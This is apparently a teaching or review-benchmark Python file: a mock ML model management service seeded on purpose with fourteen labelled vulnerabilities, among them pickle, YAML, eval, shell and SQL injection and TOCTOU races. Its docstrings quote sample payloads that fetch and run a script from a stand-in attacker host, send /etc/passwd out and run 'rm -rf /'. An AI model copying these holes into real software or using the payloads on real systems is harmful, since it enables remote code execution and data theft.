"""
demo-4-ml-pipeline.py
ML Model Management Service — contains subtle deserialization,
code injection, race conditions, and SSRF vulnerabilities
that are hard to catch in human code review.
"""

import hashlib
import hmac
import os
import pickle
import re
import sqlite3
import subprocess
import tempfile
import threading
import time
from functools import lru_cache
from pathlib import Path
from typing import Any

import yaml  # PyYAML

# ─── Model Storage ──────────────────────────────────────────


class ModelStore:
    """
    BUG 1: Pickle deserialization of untrusted data.
    pickle.loads() executes arbitrary Python code embedded in the
    payload. An attacker can craft a pickle that runs:
        os.system("curl attacker.com/shell.sh | bash")

    This is extremely dangerous because:
    - The code looks normal — "just loading a cached model"
    - pickle is the standard serialization in the ML ecosystem
    - The payload can be injected via a model-sharing platform
    """

    MODELS_DIR = Path("/var/models")

    def load_model(self, model_id: str) -> Any:
        model_path = self.MODELS_DIR / f"{model_id}.pkl"
        if not model_path.exists():
            raise FileNotFoundError(f"Model {model_id} not found")

        with open(model_path, "rb") as f:
            return pickle.load(f)  # arbitrary code execution

    def load_model_from_bytes(self, data: bytes) -> Any:
        """Even worse: accepts raw bytes from network."""
        return pickle.loads(data)  # RCE from untrusted input


# ─── Configuration ──────────────────────────────────────────


class ConfigLoader:
    """
    BUG 2: YAML deserialization with unsafe loader.
    yaml.load() with Loader=yaml.Loader (or no Loader) allows
    arbitrary Python object instantiation via YAML tags:

        !!python/object/apply:os.system ["rm -rf /"]

    This was CVE-2017-18342 and is still commonly found in code
    that was written before yaml.safe_load() became the default.
    """

    def load_config(self, config_path: str) -> dict:
        with open(config_path) as f:
            # BUG: yaml.Loader allows arbitrary object construction
            return yaml.load(f, Loader=yaml.Loader)

    def load_config_from_string(self, config_str: str) -> dict:
        """Accepts user-provided YAML — double dangerous."""
        return yaml.load(config_str, Loader=yaml.Loader)


# ─── Data Processing ────────────────────────────────────────


class DataProcessor:
    """
    BUG 3: eval() on user-controlled expression.
    The "formula" field comes from a config file or API request.
    An attacker can inject:
        __import__('os').system('id')

    The regex "validation" only checks for balanced parens and
    common math operators, but misses function calls entirely.
    """

    SAFE_PATTERN = re.compile(r"^[\d\s+\-*/().,%]+$")

    def compute_metric(self, formula: str, data: dict) -> float:
        # "Validation" that's trivially bypassable
        # Misses: __import__, eval, exec, getattr, type, etc.
        if not formula.strip():
            raise ValueError("Empty formula")

        # The check below looks reasonable but is incomplete.
        # It validates the FORMULA but then passes DATA into the eval
        # context, and data keys could shadow builtins.
        try:
            return float(eval(formula, {"__builtins__": {}}, data))
        except Exception as e:
            # BUG 4: Exception message leaks internal state
            raise ValueError(f"Formula error: {e} (data keys: {list(data.keys())})")

    """
    BUG 5: Command injection via subprocess with shell=True.
    The dataset_url comes from user input. An attacker can inject:
        https://example.com/data.csv; curl attacker.com/exfil?$(cat /etc/passwd)

    shell=True passes the string through /bin/sh, enabling command chaining.
    """

    def download_dataset(self, dataset_url: str, output_path: str) -> None:
        # "Validation" — checks for http(s) scheme only
        if not dataset_url.startswith(("http://", "https://")):
            raise ValueError("Invalid URL scheme")

        # BUG: shell=True with user input
        cmd = f"curl -sL '{dataset_url}' -o '{output_path}'"
        subprocess.run(cmd, shell=True, check=True, timeout=30)


# ─── Authentication ─────────────────────────────────────────


class AuthService:
    """
    BUG 6: Timing attack on API key comparison.
    The == operator short-circuits on the first differing byte,
    leaking key content via timing measurements.
    """

    def __init__(self, db_path: str = "auth.db"):
        self.db = sqlite3.connect(db_path, check_same_thread=False)
        self._lock = threading.Lock()
        self.db.execute("""
            CREATE TABLE IF NOT EXISTS api_keys (
                key_id TEXT PRIMARY KEY,
                key_hash TEXT NOT NULL,
                user_id TEXT NOT NULL,
                permissions TEXT DEFAULT 'read'
            )
        """)

    def validate_key(self, provided_key: str) -> bool:
        key_hash = hashlib.sha256(provided_key.encode()).hexdigest()
        row = self.db.execute(
            "SELECT key_hash FROM api_keys WHERE key_hash = ?",
            (key_hash,)
        ).fetchone()

        if not row:
            return False

        # BUG: even though we hash, the comparison is still timing-unsafe
        # if used against a pre-image attack where attacker knows the hash
        return row[0] == key_hash

    """
    BUG 7: SQL Injection in permission check via f-string.
    The key_id is user-controlled and used in a raw query.
    """

    def check_permission(self, key_id: str, required_perm: str) -> bool:
        query = f"SELECT permissions FROM api_keys WHERE key_id = '{key_id}'"
        row = self.db.execute(query).fetchone()
        if not row:
            return False
        return required_perm in row[0]


# ─── File Operations ────────────────────────────────────────


class ArtifactManager:
    """
    BUG 8: TOCTOU (Time-of-Check-Time-of-Use) race condition.
    Between checking the path and reading the file, an attacker
    can replace the file with a symlink to /etc/shadow.
    """

    ARTIFACTS_DIR = Path("/var/artifacts")

    def read_artifact(self, name: str) -> bytes:
        path = self.ARTIFACTS_DIR / name

        # Check 1: must be inside artifacts dir
        if not str(path.resolve()).startswith(str(self.ARTIFACTS_DIR)):
            raise PermissionError("Path traversal detected")

        # Check 2: must be a regular file (not a symlink)
        if path.is_symlink():
            raise PermissionError("Symlinks not allowed")

        # BUG: TOCTOU — between the checks above and the read below,
        # an attacker with local access can:
        #   1. Create a legit file "report.txt"
        #   2. Wait for checks to pass
        #   3. Replace "report.txt" with symlink to /etc/shadow
        #   4. The read below follows the symlink
        time.sleep(0.001)  # simulates I/O delay that widens the race window

        return path.read_bytes()

    """
    BUG 9: Temp file created with predictable name.
    An attacker who can predict the filename can pre-create a
    symlink at that path, causing the write to go to an arbitrary
    location (symlink attack).
    """

    def create_temp_artifact(self, content: bytes, prefix: str = "artifact") -> str:
        # BUG: predictable filename, not using mkstemp()
        filename = f"{prefix}_{int(time.time())}_{os.getpid()}.tmp"
        path = Path(tempfile.gettempdir()) / filename

        with open(path, "wb") as f:
            f.write(content)

        return str(path)


# ─── Logging ─────────────────────────────────────────────────


class AuditLogger:
    """
    BUG 10: Log injection / log forging.
    If user_input contains newlines and log-like content, an
    attacker can inject fake log entries:

        legitimate_action\n[2024-01-01] ADMIN: User escalated to root

    This can confuse log analysis tools and SIEM systems, or
    hide malicious activity in plain sight.
    """

    LOG_FILE = Path("/var/log/ml-pipeline.log")

    def log_action(self, user_id: str, action: str, detail: str) -> None:
        timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
        # BUG: no sanitization of detail — can contain \n, \r
        entry = f"[{timestamp}] user={user_id} action={action} detail={detail}\n"

        with open(self.LOG_FILE, "a") as f:
            f.write(entry)

    """
    BUG 11: Information disclosure via verbose errors.
    Stack traces sent to client reveal internal paths, library
    versions, and database schemas.
    """

    def log_error(self, error: Exception) -> dict:
        import traceback
        return {
            "error": str(error),
            "traceback": traceback.format_exc(),  # full stack trace to client
            "cwd": os.getcwd(),
            "python_path": str(Path(__file__).resolve()),
        }


# ─── Caching ─────────────────────────────────────────────────


class ResultCache:
    """
    BUG 12: lru_cache on a method with mutable default / unhashable gotcha.
    More critically: the cache is shared across all users because it's
    a module-level decorator. User A's results are served to User B
    if they query the same model_id, even if they have different
    permissions — an authorization bypass via cache poisoning.
    """

    @lru_cache(maxsize=256)
    def get_prediction(self, model_id: str, input_hash: str) -> dict:
        model = ModelStore().load_model(model_id)
        # ... run prediction ...
        return {"model_id": model_id, "result": "cached_prediction"}


# ─── Webhook Signature ──────────────────────────────────────


class WebhookVerifier:
    """
    BUG 13: Length-extension attack vulnerability.
    Using plain SHA-256 as HMAC (H(secret || message)) is vulnerable
    to length-extension attacks. The attacker can append data to
    the message and compute a valid signature without knowing the secret.

    Should use hmac.new(secret, message, hashlib.sha256) instead.
    """

    def __init__(self, secret: str):
        self.secret = secret.encode()

    def sign(self, message: bytes) -> str:
        # BUG: H(key || msg) is not HMAC — vulnerable to length extension
        h = hashlib.sha256(self.secret + message)
        return h.hexdigest()

    def verify(self, message: bytes, signature: str) -> bool:
        expected = self.sign(message)
        # BUG 14: timing-unsafe comparison again
        return expected == signature
